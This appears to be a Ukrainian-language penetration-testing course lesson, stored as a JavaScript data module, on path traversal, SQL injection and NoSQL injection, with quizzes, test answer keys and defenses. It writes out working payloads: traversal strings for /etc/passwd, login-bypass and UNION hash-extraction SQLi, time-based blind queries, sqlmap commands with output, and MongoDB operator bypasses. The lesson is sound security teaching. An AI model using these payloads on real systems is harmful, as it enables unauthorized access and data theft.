export default {
  number: '11',
  slug: 'traversal-sqli-nosqli',
  title: 'Вразливості обходу директорій, SQL/NoSQL Injection',
  subtitle: 'Вийти за межі каталогу й утягнути дані через запит: ручна техніка, sqlmap і NoSQL-оператори',
  eyebrow: 'Модуль 03 · Вебзастосунки',
  time: '15.02.2027 · 19:30',
  source: 'robot_dreams, заняття 11 · потік 2027',
  tags: ['path traversal', 'sqlmap', 'SQLi', 'NoSQLi'],
  result:
    'Traversal до лабораторних файлів, SQLi підтверджено вручну та sqlmap, NoSQL-інʼєкція перевірена ручною технікою.',
  theory: [
    { type: 'h2', id: 'why', text: 'Навіщо це заняття' },
    {
      type: 'p',
      text: 'Три класи одного кореня — введення без контексту: {{path-traversal|обхід директорій}} виходить за межі каталогу, {{sqli|SQLi}} переписує запит до БД, {{nosqli|NoSQLi}} підкидає оператори в JSON-запити.',
    },
    {
      type: 'callout', tone: 'goal', title: 'Результат заняття',
      text: 'Виконуєте traversal, доводите SQLi двома способами (Repeater і sqlmap) і пояснюєте захист БД.',
    },
    { type: 'h2', id: 'traversal', text: 'Path traversal: механіка й обходи' },
    {
      type: 'code',
      lang: 'bash',
      code: `# базовий підйом
GET /docs?file=../../../../etc/passwd

# обходи «видалення ../» (один replace)
....//....//etc/passwd
# URL-кодування
%2e%2e%2f%2e%2e%2fetc/passwd
# абсолютний шлях
GET /docs?file=/etc/passwd`,
    },
    {
      type: 'p',
      text: 'Єдина надійна перевірка на сервері — каноналізація (resolve) і перевірка, що результат усередині дозволеного каталогу. Плюс — allowlist імен файлів замість побудови шляху.',
    },
    { type: 'h2', id: 'sqli', text: 'SQL Injection: техніки' },
    {
      type: 'table',
      head: ['Техніка', 'Як виглядає', 'Швидкість', 'Коли застосовна'],
      rows: [
        ['Error-based', 'Помилка БД у відповіді', 'Швидко', 'Видно помилки'],
        ['UNION-based', 'Додає вивід у результат', 'Швидко', 'Відомий формат виводу'],
        ['Boolean blind', 'Питання так/ні', 'Повільно', 'Відповідь лише так/ні'],
        ['Time-based blind', 'Затримка `SLEEP`', 'Дуже повільно', 'Немає змін у відповіді'],
        ['Stacked', 'Додає другу команду', 'Залежить від СУБД', 'Дозволені пакети запитів'],
      ],
    },
    {
      type: 'code',
      lang: 'bash',
      code: `# ручна перевірка в Repeater (параметр логіну/пошуку)
'                       # синтаксична помилка = запит будується конкатенацією
' OR '1'='1' -- -       # класичний обхід логіну (лабораторія)

# автоматика по збереженому запиту
sqlmap -r request.txt --batch --level=3 --risk=2 --dbs`,
    },
    {
      type: 'diagram',
      kind: 'sequence',
      caption: 'Time-based blind SQLi: відповідь не змінюється, тож дані витягують за часом — умова істинна, якщо БД «засинає» перед відповіддю.',
      actors: ['Атакуючий', 'Застосунок', 'БД'],
      steps: [
        { from: 0, to: 1, label: "id=1' AND SLEEP(5)-- -" },
        { from: 1, to: 2, label: 'конкатенований запит до БД', tone: 'm' },
        { from: 2, to: 1, label: 'пауза 5 с перед відповіддю', dashed: true },
        { from: 1, to: 0, label: 'відповідь із затримкою = TRUE', dashed: true, tone: 'm' },
        { from: 0, to: 1, label: "… AND SUBSTRING(pw,1,1)>'m' AND SLEEP(5)" },
        { from: 1, to: 0, label: 'є затримка / нема → біт за бітом', dashed: true, tone: 'd' },
      ],
    },
    { type: 'h3', text: 'Розібраний приклад: UNION-SQLi вручну, далі sqlmap' },
    {
      type: 'p',
      text: 'Параметр `category` склеюється в SQL без параметризації. Спершу визначаємо кількість колонок через `ORDER BY`, потім через `UNION SELECT` витягуємо логіни й хеші у видимі колонки. Після ручного доказу віддаємо збережений запит у sqlmap для акуратного дампу.',
    },
    {
      type: 'code',
      lang: 'http',
      code: `# 1) кількість колонок: ORDER BY росте, поки не 500
GET /products?category=Gifts' ORDER BY 3-- -   -> 200 OK
GET /products?category=Gifts' ORDER BY 4-- -   -> 500 (отже, 3 колонки)

# 2) UNION у видимі текстові колонки
GET /products?category=Gifts' UNION SELECT username, password, NULL FROM users-- -

HTTP/1.1 200 OK
...<td>administrator</td><td>$2b$12$9Hk...hash</td>
   <td>carlos</td><td>$2b$12$Qa1...hash</td>`,
    },
    {
      type: 'code',
      lang: 'text',
      code: `$ sqlmap -r request.txt --batch --level=3 --risk=2 --dbs
[*] starting @ 14:31:07
sqlmap identified the following injection point(s):
Parameter: category (GET)
    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: category=Gifts' UNION ALL SELECT NULL,CONCAT(0x71,version()),NULL-- -
back-end DBMS: PostgreSQL
available databases [2]:
[*] information_schema
[*] shop`,
    },
    {
      type: 'callout',
      tone: 'case',
      title: 'Реальний кейс · MOVEit Transfer, CVE-2023-34362, 2023',
      text: 'Угруповання Cl0p використало SQL-інʼєкцію 0-day у вебінтерфейсі Progress MOVEit Transfer, щоб без автентифікації дістатися до БД і викрасти файли. Через популярність продукту для обміну файлами це вилилося в масову крадіжку даних у тисяч організацій по всьому світу. Урок для пентесту: одна SQLi в широко розгорнутому продукті масштабується до supply-chain-інциденту — параметризуйте запити навіть у «зрілому» ПЗ.',
    },
    {
      type: 'callout',
      tone: 'note', title: 'Порядок: спершу руками, потім sqlmap',
      text: 'Ручна перевірка дає розуміння, доказ і контекст; sqlmap пришвидшує дамп. Запуск сканера «на все» без розуміння дає шум, душить ціль і нічого не пояснює у звіті.',
    },
    { type: 'h2', id: 'nosqli', text: 'NoSQLi: оператори замість значень' },
    {
      type: 'code',
      lang: 'json',
      code: `// лабораторний логін: сервер приймає JSON
{ "username": "admin", "password": { "$ne": null } }
// умова «пароль не null» істинна для будь-якого пароля

// варіант через regex
{ "username": { "$regex": "^adm" }, "password": { "$ne": null } }`,
    },
    {
      type: 'p',
      text: 'SQLi і NoSQLi мають різні синтаксиси, але один захист: типізація входу й схеми валідації. У межах курсу важливо, що sqlmap тут не працює — потрібна ручна техніка в Burp.',
    },
    {
      type: 'table',
      head: ['Клас', 'Що «тече» у запит', 'Автоматизація', 'Захист'],
      rows: [
        ['SQLi', 'SQL-фрагмент', 'sqlmap', 'Параметризовані запити + min права'],
        ['NoSQLi', 'Оператор/обʼєкт', 'Ручна (Burp)', 'Типізація + схеми валідації'],
        ['Traversal', 'Шлях', 'Ручна/ffuf', 'Каноналізація + allowlist'],
      ],
    },
    { type: 'h2', id: 'mistakes', text: 'Типові помилки' },
    {
      type: 'ul',
      items: [
        '**Запускати sqlmap по всьому сайту** — шум, навантаження, ризик заблокувати акаунт.',
        '**Писати «SQLi є» без техніки й доказу** — у звіті потрібен запит/відповідь.',
        '**Плутати traversal і LFI** — traversal читає файли через шлях; LFI підключає й може виконувати.',
        '**Вважати ORM панацеєю** — сирі запити й динамічний SQL лишаються.',
      ],
    },
    { type: 'h2', id: 'quiz', text: 'Перевірка розуміння' },
    {
      type: 'quiz',
      items: [
        { q: 'Чому `....//` обходить фільтр «видалити ../»?', a: 'Фільтр видаляє середній `../`, решта склеюється в `../` — наивний replace не працює.' },
        { q: 'Blind SQLi: як судять без зміни тексту?', a: 'За boolean-різницею відповідей або за часом (time-based затримка).' },
        { q: 'Чому sqlmap — другий крок?', a: 'Ручна перевірка дає доказ і розуміння; автоматика лише пришвидшує дамп, але не пояснює знахідку.' },
        { q: 'Приклад NoSQLi на логіні?', a: '`{"$ne": null}` або `{"$gt": ""}` замість пароля: оператор проходить для будь-якого значення.' },
        { q: 'Найнадійніший захист від SQLi?', a: 'Параметризовані запити (prepared statements) + мінімальні права акаунта БД.' },
        { q: 'Як довести path traversal у звіті?', a: 'Показати запит і вміст файлу поза дозволеним каталогом (лабораторного).' },
      ],
    },
    { type: 'h2', id: 'test', text: 'Тест' },
    {
      type: 'test',
      items: [
        {
          q: 'У відповідь на апостроф у параметрі приходить `500` з текстом помилки `unterminated quoted string`. Що це означає й що робити далі?',
          options: [
            'Сервер просто аварійно впав, баг тут не підтверджено',
            'Запит склеєно конкатенацією — кандидат на SQLi',
            'Це XSS, бо у відповіді зʼявився наш апостроф',
            'Треба одразу запустити sqlmap по всьому сайту',
          ],
          answer: 1,
          explain: 'Помилка синтаксису SQL від одного апострофа — сильний сигнал, що ввід потрапляє в запит без параметризації. Наступний крок — підтвердити технікою (`OR 1=1`, UNION чи blind), а не одразу вантажити сканер по всьому домену.',
        },
        {
          q: 'Відповідь на `OR 1=1` і `OR 1=2` однакова за вмістом, але з `SLEEP(5)` сторінка відповідає на 5 с довше. Яка техніка?',
          options: [
            'Error-based інʼєкція',
            'UNION-based інʼєкція',
            'Time-based blind інʼєкція',
            'Stacked queries (пакетні)',
          ],
          answer: 2,
          explain: 'Немає ні помилки, ні різниці у вмісті — лишається канал часу: керована затримка доводить виконання умови. UNION потребує видимого виводу, error-based — видимої помилки, яких тут немає.',
        },
        {
          q: 'Логін приймає JSON. Який payload найімовірніше обійде перевірку пароля в MongoDB-застосунку?',
          options: [
            '`{"username":"admin","password":"\' OR \'1\'=\'1"}`',
            '`{"username":"admin","password":{"$ne":null}}`',
            '`{"username":"admin","password":"admin"}`',
            '`{"username":"admin\'--","password":"x"}`',
          ],
          answer: 1,
          explain: 'NoSQL-оператор `$ne: null` робить умову пароля істинною для будь-якого значення — класичний обхід. SQL-синтаксис з апострофами й `--` тут не спрацює: MongoDB не парсить SQL.',
        },
        {
          q: 'Чому ручна перевірка йде перед sqlmap?',
          options: [
            'sqlmap платний, а Repeater у Burp безкоштовний',
            'sqlmap просто не вміє техніку UNION-based',
            'Руки дають доказ і контекст, sqlmap лише дамп',
            'Так вимагає методологія OWASP для вебтестів',
          ],
          answer: 2,
          explain: 'Ручна проба показує, що саме й як ламається, і дає чистий доказ для звіту. Запуск сканера «на все» без розуміння душить ціль, ризикує блокуванням і не пояснює знахідку. sqlmap уміє і UNION, і blind — справа не в можливостях.',
        },
        {
          q: 'Який захист найнадійніше закриває SQLi?',
          options: [
            'Ретельно екранувати всі апострофи у кожному вводі',
            'WAF із чорним списком слів UNION та SELECT',
            'Використати ORM замість будь-яких сирих запитів',
            'Параметризовані запити плюс мінімальні права БД',
          ],
          answer: 3,
          explain: 'Параметризація розділяє код і дані, тож ввід узагалі не може стати SQL, а мінімальні права обмежують збиток. Екранування й WAF обходяться кодуванням і альтернативним синтаксисом, а ORM лишає діру в сирих запитах і динамічних частинах.',
        },
        {
          q: 'Застосунок на ORM. Де все одно може лишитися SQLi?',
          options: [
            'Ніде: ORM повністю захищає від будь-якої інʼєкції',
            'У сирих запитах і динамічному ORDER BY з вводу',
            'Лише у формі логіну застосунку й ніде інше',
            'Тільки якщо база даних — саме MySQL сервер',
          ],
          answer: 1,
          explain: 'ORM параметризує типові запити, але сирий SQL, конкатенований `ORDER BY`, назви колонок/таблиць із вводу параметризувати не можна — там діра лишається. Від форми логіну й типу СУБД це не залежить.',
        },
      ],
    },
    { type: 'h2', id: 'interview', text: 'Питання на співбесіді' },
    {
      type: 'quiz',
      items: [
        { q: '«Як ви тестуєте SQLi в API, де немає HTML?»', a: 'JSON-параметри, заголовки, сортування/фільтри; ручна перевірка в Repeater, далі sqlmap по request-файлу.' },
        { q: '«Чому ORM не захищає від SQLi повністю?»', a: 'Сирі SQL, динамічні ORDER BY/назви колонок і конкатенація в обхід ORM лишаються поверхнею.' },
      ],
    },
    { type: 'h2', id: 'sources', text: 'Джерела' },
    {
      type: 'ul',
      items: [
        'PortSwigger Academy: SQL injection — [portswigger.net/web-security/sql-injection](https://portswigger.net/web-security/sql-injection).',
        'sqlmap — [sqlmap.org](https://sqlmap.org/).',
        'OWASP SQL Injection Prevention Cheat Sheet — [cheatsheetseries.owasp.org](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html).',
        'robot_dreams, заняття 11 «Вразливості обходу директорій, SQL/NoSQL Injection».',
      ],
    },
    { type: 'h2', id: 'artifact', text: 'Артефакт заняття' },
    {
      type: 'callout',
      tone: 'note',
      title: 'Що здати',
      text: 'Traversal-доказ, SQLi-доказ (ручний + sqlmap-лог) і опис NoSQL-перевірки з рекомендаціями захисту БД.',
    },
  ],
  practice: [
    { type: 'h2', id: 'goal', text: 'Мета практики' },
    {
      type: 'p',
      text: 'Пройти три лабораторні цілі одним робочим циклом: гіпотеза → Repeater → автоматика → звітний рядок.',
    },
    { type: 'h2', id: 'prep', text: 'Передумови' },
    {
      type: 'ul',
      items: ['Burp; лабораторії traversal/SQLi/NoSQLi.', 'sqlmap на Kali.'],
    },
    { type: 'h2', id: 'steps', text: 'Покроково' },
    { type: 'h3', text: '1. Traversal' },
    {
      type: 'code',
      lang: 'bash',
      code: `GET /lab/fetch?file=../../../../etc/passwd`,
    },
    { type: 'h3', text: '2. SQLi: ручна перевірка і sqlmap' },
    {
      type: 'code',
      lang: 'bash',
      code: `# Repeater: апостроф змінює логіку -> кандидат
# збережіть запит у request.txt, далі:
sqlmap -r request.txt --batch --level=3 --risk=2`,
    },
    { type: 'h3', text: '3. NoSQL' },
    {
      type: 'p',
      text: 'У JSON-тілі логіну підставте оператор замість пароля й зафіксуйте відповідь: вхід без пароля — знахідка.',
    },
    { type: 'h2', id: 'verify', text: 'Як перевірити результат' },
    {
      type: 'ul',
      items: [
        'Traversal віддав файл, а не помилку.',
        'SQLi підтверджено ручним запитом, sqlmap-логом — техніка названа.',
        'NoSQL-відповідь показує обхід пароля.',
      ],
    },
    { type: 'h2', id: 'checklist', text: 'Чекліст' },
    {
      type: 'checklist',
      items: [
        'Traversal підтверджено.',
        'SQLi підтверджено вручну й автоматикою.',
        'NoSQL перевірено вручну.',
        'Захисти сформульовано (параметризація, права, схеми).',
      ],
    },
    { type: 'h2', id: 'deliver', text: 'Що здати' },
    {
      type: 'p',
      text: 'Три докази + рекомендації класів захисту.',
    },
    { type: 'h2', id: 'success', text: 'Критерії успіху' },
    {
      type: 'ul',
      items: [
        'Обираєте техніку SQLi за ознаками відповіді.',
        'Обґрунтовуєте порядок «руками → автоматика».',
        'Відрізняєте traversal від LFI.',
      ],
    },
  ],
}
